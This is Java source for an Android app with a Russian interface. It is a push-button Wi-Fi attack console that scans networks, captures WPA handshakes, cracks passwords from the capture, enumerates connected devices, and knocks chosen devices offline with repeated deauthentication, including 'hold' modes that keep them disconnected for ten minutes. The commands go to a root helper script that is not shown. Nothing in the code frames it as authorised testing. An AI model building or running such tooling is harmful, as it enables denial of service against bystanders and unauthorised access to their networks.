package org.roofvsfox.s10ctl;

import android.app.Activity;
import android.os.Bundle;
import android.widget.*;
import android.view.View;
import android.view.Gravity;
import android.graphics.Color;
import android.content.SharedPreferences;
import java.io.*;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    private TextView log;
    private Spinner spinner;
    private Spinner clientSpinner;
    private LinearLayout checks;
    private EditText noteInput;
    private final List<String[]> nets = new ArrayList<>();
    private final List<String> clients = new ArrayList<>();
    private final List<CheckBox> clientChecks = new ArrayList<>();
    private SharedPreferences prefs;
    private static final String SCRIPT = "/data/local/tmp/s10ctl.sh";

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        prefs = getSharedPreferences("s10ctl", MODE_PRIVATE);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = (int)(8 * getResources().getDisplayMetrics().density);
        root.setPadding(pad, pad, pad, pad);

        TextView title = new TextView(this);
        title.setText("S10 Wi-Fi");
        title.setTextSize(20);
        root.addView(title);

        TextView hints = new TextView(this);
        hints.setText("1 скан сетей · 2 захват и подбор · 3 деаут сети · 4 подбор по дампу\n"
            + "5 найти устройства · 6/7 переподключить всех/одно\n"
            + "8/9 держать (постоянные деауты) · 10 стоп · отметь галочками для групповых действий");
        hints.setTextSize(11);
        hints.setTextColor(Color.DKGRAY);
        root.addView(hints);

        Button scan = new Button(this);
        scan.setText("1. Сканировать сети");
        root.addView(scan);

        spinner = new Spinner(this);
        root.addView(spinner);

        LinearLayout row = new LinearLayout(this);
        Button cap = new Button(this);
        cap.setText("2. Поймать рукопожатие");
        Button deauth = new Button(this);
        deauth.setText("3. Деауты");
        row.addView(cap); row.addView(deauth);
        root.addView(row);

        Button crack = new Button(this);
        crack.setText("4. Подобрать пароль (если есть рукопожатие)");
        root.addView(crack);

        Button findClients = new Button(this);
        findClients.setText("5. Найти устройства в сети");
        root.addView(findClients);

        clientSpinner = new Spinner(this);
        root.addView(clientSpinner);

        ScrollView cscroll = new ScrollView(this);
        checks = new LinearLayout(this);
        checks.setOrientation(LinearLayout.VERTICAL);
        cscroll.addView(checks);
        root.addView(cscroll, new LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 380));

        LinearLayout noteRow = new LinearLayout(this);
        noteInput = new EditText(this);
        noteInput.setHint("заметка к устройству");
        noteInput.setTextSize(12);
        Button saveNote = new Button(this);
        saveNote.setText("Сохранить");
        noteRow.addView(noteInput, new LinearLayout.LayoutParams(0,
            LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        noteRow.addView(saveNote);
        root.addView(noteRow);

        LinearLayout row2 = new LinearLayout(this);
        Button kickAll = new Button(this);
        kickAll.setText("6. Переподключить всех");
        Button kickOne = new Button(this);
        kickOne.setText("7. Это");
        row2.addView(kickAll); row2.addView(kickOne);
        root.addView(row2);

        LinearLayout row3 = new LinearLayout(this);
        Button kickChecked = new Button(this);
        kickChecked.setText("Отключить отмеченные");
        Button holdChecked = new Button(this);
        holdChecked.setText("Держать отмеченные");
        row3.addView(kickChecked); row3.addView(holdChecked);
        root.addView(row3);

        LinearLayout row4 = new LinearLayout(this);
        Button holdAll = new Button(this);
        holdAll.setText("8. Держать всех");
        Button holdOne = new Button(this);
        holdOne.setText("9. Это");
        Button stop = new Button(this);
        stop.setText("10. Стоп");
        row4.addView(holdAll); row4.addView(holdOne); row4.addView(stop);
        root.addView(row4);

        log = new TextView(this);
        log.setTextColor(Color.WHITE);
        log.setTextSize(10);
        log.setBackgroundColor(Color.BLACK);
        ScrollView sc = new ScrollView(this);
        sc.addView(log);
        root.addView(sc, new LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        setContentView(root);

        scan.setOnClickListener(v -> runAsync("scan", 150, this::fillNets));
        cap.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("capturehs " + n[0] + " " + n[2] + " 60 /data/local/tmp/capauto.pcap", 200, null);
        });
        deauth.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("deauth " + n[0] + " 20", 150, null);
        });
        crack.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("crack /data/local/tmp/capauto.pcap " + n[0], 900, null);
        });
        findClients.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("clients " + n[0] + " " + n[2] + " 20", 120, this::fillClients);
        });
        saveNote.setOnClickListener(v -> {
            int pos = clientSpinner.getSelectedItemPosition();
            if (pos < 0 || pos >= clients.size()) { log.setText("Выбери устройство"); return; }
            String mac = clients.get(pos);
            prefs.edit().putString("note_" + mac, noteInput.getText().toString()).apply();
            fillClients(""); // обновить подписи
            log.setText("Заметка сохранена для " + mac);
        });
        kickAll.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("kickall " + n[0] + " " + join(clients) + " 5", 150, null);
        });
        kickOne.setOnClickListener(v -> {
            String mac = selectedClient();
            if (mac == null) { log.setText("Сначала найди устройства"); return; }
            runAsync("kick " + selected()[0] + " " + mac + " 10", 150, null);
        });
        kickChecked.setOnClickListener(v -> {
            String list = checkedMacs();
            if (list.isEmpty()) { log.setText("Отметь устройства галочками"); return; }
            runAsync("kickmulti " + selected()[0] + " " + list + " 5", 150, null);
        });
        holdChecked.setOnClickListener(v -> {
            String list = checkedMacs();
            if (list.isEmpty()) { log.setText("Отметь устройства галочками"); return; }
            runAsync("hold list " + selected()[0] + " " + list + " 600", 660, null);
        });
        holdAll.setOnClickListener(v -> {
            String[] n = selected();
            if (n == null) { log.setText("Сначала выбери сеть"); return; }
            runAsync("hold all " + n[0] + " " + join(clients) + " 600", 660, null);
        });
        holdOne.setOnClickListener(v -> {
            String mac = selectedClient();
            if (mac == null) { log.setText("Сначала найди устройства"); return; }
            runAsync("hold one " + selected()[0] + " " + mac + " 600", 660, null);
        });
        stop.setOnClickListener(v -> {
            try {
                File f = new File(appDir(), "stop");
                FileWriter w = new FileWriter(f);
                w.write("1"); w.close();
                log.setText("Стоп-сигнал отправлен");
            } catch (Exception ex) { log.setText("EXC: " + ex); }
        });
    }

    private String[] selected() {
        if (nets.isEmpty() || spinner.getSelectedItemPosition() < 0) return null;
        return nets.get(spinner.getSelectedItemPosition());
    }
    private String selectedClient() {
        if (clients.isEmpty() || clientSpinner.getSelectedItemPosition() < 0) return null;
        return clients.get(clientSpinner.getSelectedItemPosition());
    }
    private String checkedMacs() {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < clientChecks.size(); i++) {
            if (clientChecks.get(i).isChecked() && i < clients.size()) {
                if (sb.length() > 0) sb.append(',');
                sb.append(clients.get(i));
            }
        }
        return sb.toString();
    }
    private String join(List<String> l) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < l.size(); i++) { if (i > 0) sb.append(','); sb.append(l.get(i)); }
        if (sb.length() == 0) sb.append("none");
        return sb.toString();
    }

    private void fillNets(String out) {
        nets.clear();
        List<String> labels = new ArrayList<>();
        for (String line : out.split("\n")) {
            String[] p = line.trim().split("\\|");
            if (p.length < 3) continue;
            String ch = p[2].replace("ch=", "");
            nets.add(new String[]{p[0], p[1], ch});
            labels.add(p[1] + "  (" + p[0] + ", ch " + ch + ")");
        }
        ArrayAdapter<String> ad = new ArrayAdapter<>(this,
            android.R.layout.simple_spinner_item, labels);
        ad.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        spinner.setAdapter(ad);
        if (nets.isEmpty()) log.setText("Сети не найдены\n" + out);
    }

    private void fillClients(String out) {
        List<String> parsed = new ArrayList<>();
        for (String line : out.split("\n")) {
            String t = line.trim();
            if (t.matches("[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}")) parsed.add(t);
        }
        if (!parsed.isEmpty()) clients.clear();
        if (parsed.isEmpty() && clients.isEmpty()) { log.setText("Устройства не найдены\n" + out); return; }
        if (!parsed.isEmpty()) clients.addAll(parsed);
        List<String> labels = new ArrayList<>();
        for (String mac : clients) {
            String note = prefs.getString("note_" + mac, "");
            labels.add(note.isEmpty() ? mac : mac + " — " + note);
        }
        ArrayAdapter<String> ad = new ArrayAdapter<>(this,
            android.R.layout.simple_spinner_item, labels);
        ad.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        clientSpinner.setAdapter(ad);
        checks.removeAllViews();
        clientChecks.clear();
        for (String mac : clients) {
            String note = prefs.getString("note_" + mac, "");
            CheckBox cb = new CheckBox(this);
            cb.setText(note.isEmpty() ? mac : mac + " — " + note);
            cb.setTextSize(12);
            checks.addView(cb);
            clientChecks.add(cb);
        }
    }

    private File appDir() {
        File d = getExternalFilesDir(null);
        if (d == null) d = new File("/sdcard/Android/data/org.roofvsfox.s10ctl/files");
        d.mkdirs();
        return d;
    }

    private void runAsync(String cmd, java.util.function.Consumer<String> done) {
        runAsync(cmd, 180, done);
    }
    private void runAsync(String cmd, int timeout, java.util.function.Consumer<String> done) {
        log.setText("$ " + cmd + "\n...");
        new Thread(() -> {
            String out = exec(cmd, timeout);
            runOnUiThread(() -> {
                if (done != null) done.accept(out);
                log.append("\n" + out);
            });
        }).start();
    }

    private String exec(String cmd, int timeoutSec) {
        File dir = appDir();
        File out = new File(dir, "out");
        File req = new File(dir, "cmd");
        out.delete();
        try {
            FileWriter w = new FileWriter(req);
            w.write(cmd);
            w.close();
        } catch (Exception ex) { return "EXC: " + ex; }
        long deadline = System.currentTimeMillis() + timeoutSec * 1000L;
        while (System.currentTimeMillis() < deadline) {
            if (out.exists()) {
                try {
                    StringBuilder sb = new StringBuilder();
                    BufferedReader r = new BufferedReader(new FileReader(out));
                    String l;
                    while ((l = r.readLine()) != null) sb.append(l).append('\n');
                    r.close();
                    out.delete();
                    return sb.toString();
                } catch (Exception ex) { return "EXC: " + ex; }
            }
            try { Thread.sleep(500); } catch (InterruptedException ie) {}
        }
        return "TIMEOUT: команда не завершилась";
    }
}
